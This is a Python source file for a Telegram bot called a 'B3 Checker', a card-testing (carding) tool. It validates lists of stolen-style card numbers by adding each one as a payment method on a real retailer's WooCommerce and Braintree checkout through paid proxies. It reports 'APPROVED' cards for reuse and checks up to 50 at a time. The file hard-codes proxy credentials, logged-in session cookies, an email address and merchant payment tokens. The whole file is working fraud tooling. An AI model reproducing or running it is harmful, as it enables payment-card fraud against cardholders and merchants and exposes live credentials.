# b3.py - B3 Checker for Telegram Bot
import requests
import re
import base64
from bs4 import BeautifulSoup
import time
import json
import random
import urllib3
from typing import Dict, Optional, Tuple, List

# Disable SSL warnings
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

class B3Checker:
    def __init__(self):
        # Proxy configuration
        self.proxies = {
            'http': 'http://656:ryJPv%210sSWTW@p101.squidproxies.com:9252',
            'https': 'http://656:ryJPv%210sSWTW@p101.squidproxies.com:9252'
        }
        
        # Provided cookies and headers
        self.cookies = {
            'ccid.90027420': '338975451.4479194007',
            '__attentive_id': '867b57a36c2a43a49723a253622d0b71',
            '__attentive_cco': '1756367451975',
            'checkout_continuity_service': '17451bee-de0c-4628-bbcc-b9f8b1c70c6b',
            'tracker_device': '17451bee-de0c-4628-bbcc-b9f8b1c70c6b',
            '_ga': 'GA1.1.707844073.1756367453',
            'datadome': '_g6NMCNTqAbT_vS5q3A_PA0LcuIpv4MXu0S9PZc3tMWa0RyZXSOCoNa4Dzd9XmLmcBFW20xU_2xEY6USMoEwYonwsnp4NJVqkhvDj_hJDVh9Rdx9bvvizEjW~JV~W~7x',
            'sbjs_migrations': '1418474375998%3D1',
            'sbjs_current_add': 'fd%3D2025-12-16%2013%3A37%3A07%7C%7C%7Cep%3Dhttps%3A%2F%2Fwww.calipercovers.com%2F%3Fsrsltid%3DAfmBOoomolHA199lY0MmDGnCNIFSmBIjccHDxIwG-_hfsN1s51gw7C99%7C%7C%7Crf%3Dhttps%3A%2F%2Fwww.google.com%2F',
            'sbjs_first_add': 'fd%3D2025-12-16%2013%3A37%3A07%7C%7C%7Cep%3Dhttps%3A%2F%2Fwww.calipercovers.com%2F%3Fsrsltid%3DAfmBOoomolHA199lY0MmDGnCNIFSmBIjccHDxIwG-_hfsN1s51gw7C99%7C%7C%7Crf%3Dhttps%3A%2F%2Fwww.google.com%2F',
            'sbjs_current': 'typ%3Dorganic%7C%7C%7Csrc%3Dgoogle%7C%7C%7Cmdm%3Dorganic%7C%7C%7Ccmp%3D%28none%29%7C%7C%7Ccnt%3D%28none%29%7C%7C%7Ctrm%3D%28none%29%7C%7C%7Cid%3D%28none%29%7C%7C%7Cplt%3D%28none%29%7C%7C%7Cfmt%3D%28none%29%7C%7C%7Ctct%3D%28none%29',
            'sbjs_first': 'typ%3Dorganic%7C%7C%7Csrc%3Dgoogle%7C%7C%7Cmdm%3Dorganic%7C%7C%7Ccmp%3D%28none%29%7C%7C%7Ccnt%3D%28none%29%7C%7C%7Ctrm%3D%28none%29%7C%7C%7Cid%3D%28none%29%7C%7C%7Cplt%3D%28none%29%7C%7C%7Cfmt%3D%28none%29%7C%7C%7Ctct%3D%28none%29',
            'sbjs_udata': 'vst%3D1%7C%7C%7Cuip%3D%28none%29%7C%7C%7Cuag%3DMozilla%2F5.0%20%28Windows%20NT%2010.0%3B%20Win64%3B%20x64%29%20AppleWebKit%2F537.36%20%28KHTML%2C%20like%20Gecko%29%20Chrome%2F143.0.0.0%20Safari%2F537.36',
            'cf_clearance': 'nq5EeLmWFjzXyYqk6Nj_WenmZavmuRyZlYH1eikgPf4-1765894027-1.2.1.1-..FXcHCP_i1FqQ0d_H_tVzNb_P.hfG8mzTM_4J4FuUpj9Qk9KGbYxI8f8iUDAzX5nTWvGF6K1eqZ_qhxgzJGuohVzSt2OCvfWmC4xyIUWP9rZ55T1hhMh_WQZ6k7iBlB.Qbn_XCltC1os0F3BK_Z9x1fZmIVxmRpnzBFMQREdAm748FqdmQtjges8ay7wiSd8SFqEIpYGIp6ahe2swBY.i8TWBe3gTAayk8j0Nc_HxI',
            '_attn_': 'eyJ1Ijoie1wiY29cIjoxNzU2MzY3NDUxOTczLFwidW9cIjoxNzU2MzY3NDUxOTczLFwibWFcIjoyMTkwMCxcImluXCI6ZmFsc2UsXCJ2YWxcIjpcIjg2N2I1N2EzNmMyYTQzYTQ5NzIzYTI1MzYyMmQwYjcxXCJ9In0=',
            '__attentive_session_id': 'a4d20dddc0784e579790423a6b4badaa',
            '_fbp': 'fb.1.1765894033680.633375564113438005',
            '__attentive_dv': '1',
            'rl_visitor_history': '9ab458c8-1d47-418e-8c87-ad9b757bf4f4',
            'sifi_user_id': 'AD0747E9722F4BB8B5AD8E90F27680A3',
            '__attentive_ss_referrer': 'https://www.google.com/',
            'yotpo_pixel': '927c87f8-49a1-477d-bf0d-8a9fe408c706',
            '_sp_ses.d8f1': '*',
            'attntv_mstore_email': 'sexkrogaandmardo@gmail.com:0',
            'wordpress_logged_in_9a06d022e5a0d800df86e500459c6102': 'sexkrogaandmardo%40gmail.com%7C1767103677%7C0DVJLa5ckLmVEhLygAhJ7xyTuMyilchvUgAFu7eNwSN%7C4657ffb7c1832f573fe9f894b9021b49d3e22e3861ecabfa3916f94646ffcd19',
            'wfwaf-authcookie-0cfc0dfc6182cc86058203ff9ed084fe': '1184700%7Cother%7Cread%7C0cc4ccf60c226cbcf0238df8a8f938af54820e3593c100893b2c8f2cc706b03e',
            '__kla_id': 'eyJjaWQiOiJaR1pqTm1GbE1qQXRZVE14WWkwME5EUTJMV0ptWldJdE1ETmlOVEk1T1RnNU16SmgiLCIkZXhjaGFuZ2VfaWQiOiIwSGFSSG1vT0tMNkdXZmVVZ3FuRTdrUnUwSDFCSjBZQTl4MWlsM2FraXRBd3lQVVlJa1hZQzNpV1RYdWdXVkxpLkt4ZFJHViJ9',
            '_gcl_au': '1.1.629388125.1765894029.1161074818.1765894054.1765894121',
            'sbjs_session': 'pgs%3D14%7C%7C%7Ccpg%3Dhttps%3A%2F%2Fwww.calipercovers.com%2Fmy-account%2Fadd-payment-method%2F',
            '_uetsid': '8599a190da8811f0b19a63fb8ea6ecc1',
            '_uetvid': 'b8ea41b083e311f0a6a9476c7a9aaa91',
            '__attentive_pv': '14',
            '_sp_id.d8f1': '175519edeb71996e.1756367452.2.1765894391.1756368265',
            '_ga_9VQF57TW94': 'GS2.1.s1765894031$o2$g1$t1765894394$j2$l0$h0',
        }

        self.headers = {
            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
            'accept-language': 'en-US,en;q=0.9',
            'cache-control': 'no-cache',
            'content-type': 'application/x-www-form-urlencoded',
            'origin': 'https://www.calipercovers.com',
            'pragma': 'no-cache',
            'priority': 'u=0, i',
            'referer': 'https://www.calipercovers.com/my-account/add-payment-method/',
            'sec-ch-ua': '"Google Chrome";v="143", "Chromium";v="143", "Not A(Brand";v="24"',
            'sec-ch-ua-mobile': '?0',
            'sec-ch-ua-platform': '"Windows"',
            'sec-fetch-dest': 'document',
            'sec-fetch-mode': 'navigate',
            'sec-fetch-site': 'same-origin',
            'sec-fetch-user': '?1',
            'upgrade-insecure-requests': '1',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36',
        }
        
        print("✅ B3 Checker initialized!")

    def check_status(self, result: str) -> Tuple[str, str, bool]:
        """Check status and extract reason"""
        # First, check if the message contains "Reason:" and extract the specific reason
        if "Reason:" in result:
            # Extract everything after "Reason:"
            reason_part = result.split("Reason:", 1)[1].strip()

            # Check if it's one of the approved patterns
            approved_patterns = [
                'Nice! New payment method added',
                'Payment method successfully added.',
                'Insufficient Funds',
                'Gateway Rejected: avs',
                'Duplicate',
                'Payment method added successfully',
                'Invalid postal code or street address',
                'You cannot add a new payment method so soon after the previous one. Please wait for 20 seconds',
            ]

            cvv_patterns = [
                'CVV',
                'Gateway Rejected: avs_and_cvv',
                'Card Issuer Declined CVV',
                'Gateway Rejected: cvv'
            ]

            # Check if the extracted reason matches approved patterns
            for pattern in approved_patterns:
                if pattern in result:
                    return "APPROVED", "Approved", True

            # Check if the extracted reason matches CVV patterns
            for pattern in cvv_patterns:
                if pattern in reason_part:
                    return "DECLINED", "Reason: CVV", False

            # Return the extracted reason for declined cards
            return "DECLINED", reason_part, False

        # If "Reason:" is not found, use the original logic
        approved_patterns = [
            'Nice! New payment method added',
            'Payment method successfully added.',
            'Insufficient Funds',
            'Gateway Rejected: avs',
            'Duplicate',
            'Payment method added successfully',
            'Invalid postal code or street address',
            'You cannot add a new payment method so soon after the previous one. Please wait for 20 seconds',
        ]

        cvv_patterns = [
            'Reason: CVV',
            'Gateway Rejected: avs_and_cvv',
            'Card Issuir Declined CVV',
            'Gateway Rejected: cvv'
        ]

        for pattern in approved_patterns:
            if pattern in result:
                return "APPROVED", "Approved", True

        for pattern in cvv_patterns:
            if pattern in result:
                return "DECLINED", "Reason: CVV", False

        return "DECLINED", result, False

    def get_bin_info(self, bin_num: str) -> Dict:
        """Get BIN information"""
        # BIN database
        bin_data = {
            '474165': {'brand': 'VISA', 'type': 'DEBIT', 'bank': 'CHASE BANK', 'country': 'UNITED STATES'},
            '531260': {'brand': 'MASTERCARD', 'type': 'CREDIT', 'bank': 'CAPITAL ONE', 'country': 'UNITED STATES'},
            '403163': {'brand': 'VISA', 'type': 'DEBIT', 'bank': 'WELLS FARGO', 'country': 'UNITED STATES'},
            '424242': {'brand': 'VISA', 'type': 'CREDIT', 'bank': 'BANK OF AMERICA', 'country': 'UNITED STATES'},
            '555555': {'brand': 'MASTERCARD', 'type': 'CREDIT', 'bank': 'CITIBANK', 'country': 'UNITED STATES'},
            '378282': {'brand': 'AMEX', 'type': 'CREDIT', 'bank': 'AMERICAN EXPRESS', 'country': 'UNITED STATES'},
            '371449': {'brand': 'AMEX', 'type': 'CREDIT', 'bank': 'AMERICAN EXPRESS', 'country': 'UNITED STATES'},
            '601100': {'brand': 'DISCOVER', 'type': 'CREDIT', 'bank': 'DISCOVER BANK', 'country': 'UNITED STATES'},
            '356600': {'brand': 'JCB', 'type': 'CREDIT', 'bank': 'JCB INTERNATIONAL', 'country': 'JAPAN'},
            '455702': {'brand': 'VISA', 'type': 'CREDIT', 'bank': 'UNICREDIT SPA', 'country': 'ITALY'},
            '525478': {'brand': 'MASTERCARD', 'type': 'DEBIT', 'bank': 'INTESA SANPAOLO', 'country': 'ITALY'},
        }
        
        if bin_num[:6] in bin_data:
            info = bin_data[bin_num[:6]]
        else:
            first_digit = bin_num[0]
            if first_digit == '4':
                info = {'brand': 'VISA', 'type': 'DEBIT', 'bank': 'JPMORGAN CHASE BANK', 'country': 'UNITED STATES'}
            elif first_digit == '5':
                info = {'brand': 'MASTERCARD', 'type': 'CREDIT', 'bank': 'BANK OF AMERICA', 'country': 'UNITED STATES'}
            elif first_digit == '3':
                info = {'brand': 'AMEX', 'type': 'CREDIT', 'bank': 'AMERICAN EXPRESS', 'country': 'UNITED STATES'}
            elif first_digit == '6':
                info = {'brand': 'DISCOVER', 'type': 'CREDIT', 'bank': 'DISCOVER BANK', 'country': 'UNITED STATES'}
            else:
                info = {'brand': 'VISA', 'type': 'DEBIT', 'bank': 'UNKNOWN BANK', 'country': 'UNKNOWN'}
        
        country_emojis = {
            'UNITED STATES': '🇺🇸', 'ITALY': '🇮🇹', 'JAPAN': '🇯🇵',
            'UNITED KINGDOM': '🇬🇧', 'CANADA': '🇨🇦', 'AUSTRALIA': '🇦🇺',
            'GERMANY': '🇩🇪', 'FRANCE': '🇫🇷', 'SPAIN': '🇪🇸'
        }
        
        emoji = country_emojis.get(info['country'], '🏳️')
        
        return {
            'brand': info['brand'],
            'type': info['type'],
            'bank': info['bank'],
            'country': info['country'],
            'emoji': emoji
        }

    def check_single_card(self, card_data: str) -> Dict:
        """Check a single credit card and return detailed result"""
        start_time = time.time()

        try:
            # Parse card data
            if '|' in card_data:
                parts = [p.strip() for p in card_data.split('|')]
            else:
                return {
                    'error': True,
                    'message': "❌ Invalid format. Use: cc|mm|yy|cvv"
                }
        
            if len(parts) < 4:
                return {
                    'error': True,
                    'message': "❌ Invalid format. Use: cc|mm|yy|cvv"
                }
            
            n, mm, yy, cvc = parts[0], parts[1], parts[2], parts[3]
            cc_clean = ''.join(filter(str.isdigit, n))
            
            if len(cc_clean) < 15 or len(cc_clean) > 16:
                return {
                    'error': True,
                    'message': "❌ Invalid card number"
                }
            
            if len(yy) == 2:
                yy_full = '20' + yy
            else:
                yy_full = yy
            
            domain_url = "https://www.calipercovers.com"
            
            # Get fresh authorization tokens
            headers_get = self.headers.copy()
            headers_get['accept'] = 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7'
            headers_get['referer'] = f'{domain_url}/my-account/payment-methods/'
            
            response = requests.get(
                f'{domain_url}/my-account/add-payment-method/',
                cookies=self.cookies,
                headers=headers_get,
                proxies=self.proxies,
                verify=False,
                timeout=30
            )
            
            if response.status_code != 200:
                end_time = time.time()
                elapsed_time = end_time - start_time
                return {
                    'error': True,
                    'message': f"❌ Failed to fetch payment page, status code: {response.status_code} (Time: {elapsed_time:.2f}s)"
                }

            # Get add_nonce
            add_nonce = re.findall('name="woocommerce-add-payment-method-nonce" value="(.*?)"', response.text)
            if not add_nonce:
                end_time = time.time()
                elapsed_time = end_time - start_time
                return {
                    'error': True,
                    'message': f"❌ Failed to get nonce (Time: {elapsed_time:.2f}s)"
                }

            # Get authorization token
            i0 = response.text.find('wc_braintree_client_token = ["')
            if i0 == -1:
                end_time = time.time()
                elapsed_time = end_time - start_time
                return {
                    'error': True,
                    'message': f"❌ Client token not found (Time: {elapsed_time:.2f}s)"
                }
            
            i1 = response.text.find('"]', i0)
            token = response.text[i0 + 30:i1]
            
            try:
                decoded_text = base64.b64decode(token).decode('utf-8')
                au = re.findall(r'"authorizationFingerprint":"(.*?)"', decoded_text)
                if not au:
                    end_time = time.time()
                    elapsed_time = end_time - start_time
                    return {
                        'error': True,
                        'message': f"❌ Failed to get authorization (Time: {elapsed_time:.2f}s)"
                    }
                au = au[0]
            except Exception as e:
                end_time = time.time()
                elapsed_time = end_time - start_time
                return {
                    'error': True,
                    'message': f"❌ Error decoding token: {str(e)} (Time: {elapsed_time:.2f}s)"
                }

            # Generate a random device session ID
            device_session_id = ''.join(random.choices('0123456789abcdef', k=32))
            correlation_id = ''.join(random.choices('0123456789abcdef', k=8)) + '-' + ''.join(random.choices('0123456789abcdef', k=4)) + '-' + ''.join(random.choices('0123456789abcdef', k=4)) + '-' + ''.join(random.choices('0123456789abcdef', k=4)) + '-' + ''.join(random.choices('0123456789abcdef', k=12))
            
            json_data = {
                'clientSdkMetadata': {
                    'source': 'client',
                    'integration': 'custom',
                    'sessionId': 'cc600ecf-f0e1-4316-ac29-7ad78aeafccd',
                },
                'query': 'mutation TokenizeCreditCard($input: TokenizeCreditCardInput!) {   tokenizeCreditCard(input: $input) {     token     creditCard {       bin       brandCode       last4       cardholderName       expirationMonth      expirationYear      binData {         prepaid         healthcare         debit         durbinRegulated         commercial         payroll         issuingBank         countryOfIssuance         productId       }     }   } }',
                'variables': {
                    'input': {
                        'creditCard': {
                            'number': cc_clean,
                            'expirationMonth': mm,
                            'expirationYear': yy_full,
                            'cvv': cvc,
                            'billingAddress': {
                                'postalCode': '10080',
                                'streetAddress': '147 street',
                            },
                        },
                        'options': {
                            'validate': False,
                        },
                    },
                },
                'operationName': 'TokenizeCreditCard',
            }

            headers_token = {
                'authorization': f'Bearer {au}',
                'braintree-version': '2018-05-10',
                'content-type': 'application/json',
                'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36',
            }

            response = requests.post(
                'https://payments.braintree-api.com/graphql',
                headers=headers_token,
                json=json_data,
                proxies=self.proxies,
                verify=False,
                timeout=30
            )

            if response.status_code != 200:
                end_time = time.time()
                elapsed_time = end_time - start_time
                return {
                    'error': True,
                    'message': f"❌ Tokenization failed, status code: {response.status_code} (Time: {elapsed_time:.2f}s)"
                }

            try:
                token_data = response.json()
                if not (token_data and 'data' in token_data and 'tokenizeCreditCard' in token_data['data'] and 'token' in token_data['data']['tokenizeCreditCard']):
                    end_time = time.time()
                    elapsed_time = end_time - start_time
                    return {
                        'error': True,
                        'message': f"❌ Invalid or missing token data (Time: {elapsed_time:.2f}s)"
                    }
                
                token = token_data['data']['tokenizeCreditCard']['token']
                
                headers_submit = self.headers.copy()
                headers_submit['content-type'] = 'application/x-www-form-urlencoded'

                data = {
                    'payment_method': 'braintree_cc',
                    'braintree_cc_nonce_key': token,
                    'braintree_cc_device_data': f'{{"device_session_id":"{device_session_id}","fraud_merchant_id":null,"correlation_id":"{correlation_id}"}}',
                    'braintree_cc_3ds_nonce_key': '',
                    'braintree_cc_config_data': '{"environment":"production","clientApiUrl":"https://api.braintreegateway.com:443/merchants/dqh5nxvnwvm2qqjh/client_api","assetsUrl":"https://assets.braintreegateway.com","analytics":{"url":"https://client-analytics.braintreegateway.com/dqh5nxvnwvm2qqjh"},"merchantId":"dqh5nxvnwvm2qqjh","venmo":"off","graphQL":{"url":"https://payments.braintree-api.com/graphql","features":["tokenize_credit_cards"]},"kount":{"kountMerchantId":null,"challenges":["cvv","postal_code"],"creditCards":{"supportedCardTypes":["MasterCard","Visa","Discover","JCB","American Express","UnionPay"]},"threeDSecureEnabled":false,"threeDSecure":null,"androidPay":{"displayName":"Bestop Premium Accessories Group","enabled":true,"environment":"production","googleAuthorizationFingerprint":"eyJraWQiOiIyMDE4MDQyNjE2LXByb2R1Y3Rpb24iLCJpc3MiOiJodHRwczovL2FwaS5icmFpbnRyZWVnYXRld2F5LmNvbSIsImFsZyI6IkVTMjU2In0.eyJleHAiOjE3NjYxNTM1MzgsImp0aSI6IjMwZGRmMjU2LWFjYjItNDliMS04MzBiLWJlNTQ2ZjQ4YmIyYSIsInN1YiI6ImRxaDVueHZud3ZtMnFxamgiLCJpc3MiOiJodHRwczovL2FwaS5icmFpbnRyZWVnYXRld2F5LmNvbSIsIm1lcmNoYW50Ijp7InB1YmxpY19pZCI6ImRxaDVueHZud3ZtMnFxamgiLCJ2ZXJpZnlfY2FyZF9ieV9kZWZhdWx0IjpmYWxzZSwidmVyaWZ5X3dhbGxldF9ieV9kZWZhdWx0IjpmYWxzZX0sInJpZ2h0cyI6WyJ0b2tlbml6ZV9hbmRyb2lkX3BheSJdLCJvcHRpb25zIjp7fX0.y8Dkag3LKGq9zIPfqh011ssGTELzkZelKv_JqvNRmDOrFQ-p3WzhYIq2lPdONFhjv_YplmAvyR9YWPH7COGJoQ","paypalClientId":"Aanbm5zGT-CMkR5AJKJ9R0LktPqlXIozDCC53LCa23sAUwtjDAjwG3plTmG7-DjtR3cFuvp4JJ-FwV5e","supportedNetworks":["visa","mastercard","amex","discover"]},"payWithVenmo":{"merchantId":"4042552878213091679","accessToken":"access_token$production$dqh5nxvnwvm2qqjh$d9918bec102e9ab038971ac225e91fc1","environment":"production","enrichedCustomerDataEnabled":true},"paypalEnabled":true,"paypal":{"displayName":"Bestop Premium Accessories Group","clientId":"Aanbm5zGT-CMkR5AJKJ9R0LktPqlXIozDCC53LCa23sAUwtjDAjwG3plTmG7-DjtR3cFuvp4JJ-FwV5e","assetsUrl":"https://checkout.paypal.com","environment":"live","environmentNoNetwork":false,"unvettedMerchant":false,"braintreeClientId":"ARKrYRDh3AGXDzW7sO_3bSkq-U1C7HG_uWNC-z57LjYSDNUOSaOtIa9q6VpW","billingAgreementsEnabled":true,"merchantAccountId":"bestoppremiumaccessoriesgroup_instant","payeeEmail":null,"currencyIsoCode":"USD"}}',
                    'woocommerce-add-payment-method-nonce': add_nonce[0],
                    '_wp_http_referer': '/my-account/add-payment-method/',
                    'woocommerce_add_payment_method': '1',
                }

                response = requests.post(
                    f'{domain_url}/my-account/add-payment-method/',
                    cookies=self.cookies,
                    headers=headers_submit,
                    data=data,
                    proxies=self.proxies,
                    verify=False,
                    timeout=30
                )

                end_time = time.time()
                elapsed_time = end_time - start_time

                if response.status_code != 200:
                    return {
                        'error': True,
                        'message': f"❌ Payment submission failed, status code: {response.status_code} (Time: {elapsed_time:.2f}s)"
                    }

                soup = BeautifulSoup(response.text, 'html.parser')
                error_div = soup.find('div', class_='woocommerce-notices-wrapper')
                message = error_div.get_text(strip=True) if error_div else "❌ Unknown error"
                
                status, reason, approved = self.check_status(message)
                
                # Get BIN info
                bin_info = self.get_bin_info(cc_clean[:6])
                
                # Clean up reason for display
                if "message key not found" in reason.lower():
                    reason = "CARD_DECLINED"
                elif "Your card was declined." in reason:
                    reason = "CARD_DECLINED"
                
                # Format for Telegram
                if approved:
                    status_text = "APPROVED ✅"
                else:
                    status_text = "DECLINED ❌"
                
                formatted = f"""
<code>#B3_Auth ⚡
━━━━━━━━━━━━━━━━━━━━━━━━━━━━
[ϟ] 𝐂𝐚𝐫𝐝: {cc_clean}
[ϟ] 𝐒𝐭𝐚𝐭𝐮𝐬: {status_text}
[ϟ] 𝐑𝐞𝐬𝐩𝐨𝐧𝐬𝐞: {reason}
━━━━━━━━━━━━━━━━━━━━━━━━━━━━
[ϟ] 𝐁𝐢𝐧: {bin_info['brand']} - {bin_info['type']}
[ϟ] 𝐁𝐚𝐧𝐤: {bin_info['bank']} {bin_info['emoji']}
[ϟ] 𝐂𝐨𝐮𝐧𝐭𝐫𝐲: {bin_info['country']} {bin_info['emoji']}
━━━━━━━━━━━━━━━━━━━━━━━━━━━━
[⌥] 𝐓𝐢𝐦𝐞: {elapsed_time:.2f}s
[⌥] 𝐂𝐡𝐞𝐜𝐤𝐞𝐝 𝐛𝐲: B3 Checker™
━━━━━━━━━━━━━━━━━━━━━━━━━━━━
[⌤] 𝐁𝐨𝐭 𝐎𝐰𝐧𝐞𝐫: @Mr_Proffesser - 🍀</code>
"""
                
                return {
                    'error': False,
                    'formatted': formatted,
                    'card_data': f"{cc_clean}|{mm}|{yy_full}|{cvc}",
                    'status': "APPROVED" if approved else "DECLINED",
                    'reason': reason,
                    'time': elapsed_time,
                    'approved': approved
                }

            except ValueError as e:
                end_time = time.time()
                elapsed_time = end_time - start_time
                return {
                    'error': True,
                    'message': f"❌ Invalid JSON response: {str(e)} (Time: {elapsed_time:.2f}s)"
                }

        except requests.exceptions.Timeout:
            end_time = time.time()
            elapsed_time = end_time - start_time
            return {
                'error': True,
                'message': f"❌ Request timeout (Time: {elapsed_time:.2f}s)"
            }
        except Exception as e:
            end_time = time.time()
            elapsed_time = end_time - start_time
            return {
                'error': True,
                'message': f"❌ Error: {str(e)} (Time: {elapsed_time:.2f}s)"
            }

    def check_multiple_cards(self, cards_data: str) -> Dict:
        """Check multiple cards and return summary"""
        # Parse multiple cards
        cards = []
        for line in cards_data.strip().split('\n'):
            line = line.strip()
            if line and '|' in line:
                cards.append(line)
        
        if not cards:
            return {
                'error': True,
                'message': "❌ No valid cards found!"
            }
        
        if len(cards) > 50:
            cards = cards[:50]
        
        results = []
        valid_cards = []
        
        for i, card_data in enumerate(cards, 1):
            print(f"Checking card {i}/{len(cards)}...")
            result = self.check_single_card(card_data)
            results.append(result)
            
            if not result.get('error') and result.get('approved'):
                valid_cards.append(result['card_data'])
        
        # Calculate summary
        total = len(cards)
        approved = sum(1 for r in results if not r.get('error') and r.get('approved'))
        declined = total - approved
        
        # Format summary for Telegram
        summary = f"""
<code>┌──────────────────────────────┐
│      B3 MULTI-CHECK RESULTS    │
├──────────────────────────────┤
│ Total Checked ➜ {total}
│ Approved ➜ {approved} ✅
│ Declined ➜ {declined} ❌
│ Success Rate ➜ {(approved/total*100):.1f}%
│ 
│ Checker ➜ B3 Checker™
│ Dev ➜ @Mr_Proffesser
└──────────────────────────────┘</code>
"""
        
        if valid_cards:
            summary += f"\n\n<code>✅ VALID CARDS ({len(valid_cards)}):</code>\n"
            for i, card in enumerate(valid_cards, 1):
                summary += f"<code>{i}. {card}</code>\n"
        
        return {
            'error': False,
            'summary': summary,
            'total': total,
            'approved': approved,
            'declined': declined,
            'valid_cards': valid_cards
        }

    def check_card(self, card_data: str) -> str:
        """Backward compatibility method"""
        result = self.check_single_card(card_data)
        if result.get('error'):
            return result['message']
        else:
            # Return dictionary for Telegram bot to process
            return {
                'formatted': result['formatted'],
                'card_data': result['card_data'],
                'status': result['status'],
                'reason': result['reason'],
                'time': result['time']
            }

# Test the checker
if __name__ == "__main__":
    checker = B3Checker()
    
    # Test single card
    test_card = "4242424242424242|12|25|123"
    print(f"Testing single card: {test_card}")
    
    result = checker.check_single_card(test_card)
    
    if result.get('error'):
        print(f"Error: {result['message']}")
    else:
        print("✅ B3 Checker working!")
        print(f"Status: {result['status']}")
        print(f"Time: {result['time']:.2f}s")
        print(f"Card Data: {result['card_data']}")
        print("\nFormatted Output:")
        print(result['formatted'])
    
    # Test multiple cards
    print("\n\nTesting multiple cards...")
    test_cards = """4242424242424242|12|25|123
5555555555554444|11|26|456
378282246310005|12|27|789"""
    
    result = checker.check_multiple_cards(test_cards)
    if result.get('error'):
        print(f"Error: {result['message']}")
    else:
        print("✅ Multi-check working!")
        print(f"Total: {result['total']}")
        print(f"Approved: {result['approved']}")
        print(f"Declined: {result['declined']}")
        print("\nSummary Output:")
        print(result['summary'])
